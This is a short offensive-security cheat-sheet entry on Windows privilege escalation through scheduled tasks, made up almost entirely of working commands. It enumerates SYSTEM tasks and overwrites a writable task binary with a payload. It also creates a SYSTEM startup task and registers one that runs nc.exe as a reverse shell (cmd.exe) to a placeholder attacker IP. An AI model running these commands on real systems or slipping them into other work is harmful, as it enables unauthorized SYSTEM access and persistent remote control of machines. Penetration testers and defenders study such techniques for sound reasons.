# Scheduled Task Abuse

Scheduled tasks running as SYSTEM with writable actions or misconfigured permissions provide escalation paths.

```powershell
# Enumerate scheduled tasks
schtasks /query /fo LIST /v > C:\Users\Public\tasks.txt

# Find tasks running as SYSTEM
schtasks /query /fo LIST /v | findstr /i "SYSTEM" -B 5

# Check permissions on task action binaries
icacls "C:\Path\To\Task\Binary.exe"

# If the binary is writable
copy C:\Users\Public\payload.exe "C:\Path\To\Task\Binary.exe"

# Check task file permissions (XML definitions)
.\accesschk64.exe -uwq "C:\Windows\System32\Tasks" /accepteula

# Create a new scheduled task (requires appropriate permissions)
schtasks /create /tn "Escalate" /tr "C:\Users\Public\payload.exe" /sc onstart /ru SYSTEM

# Using PowerShell
$action = New-ScheduledTaskAction -Execute "C:\Users\Public\nc.exe" -Argument "attacker_ip 4444 -e cmd.exe"
$trigger = New-ScheduledTaskTrigger -AtStartup
$principal = New-ScheduledTaskPrincipal -UserId "SYSTEM" -RunLevel Highest
Register-ScheduledTask -TaskName "Escalate" -Action $action -Trigger $trigger -Principal $principal
```

---
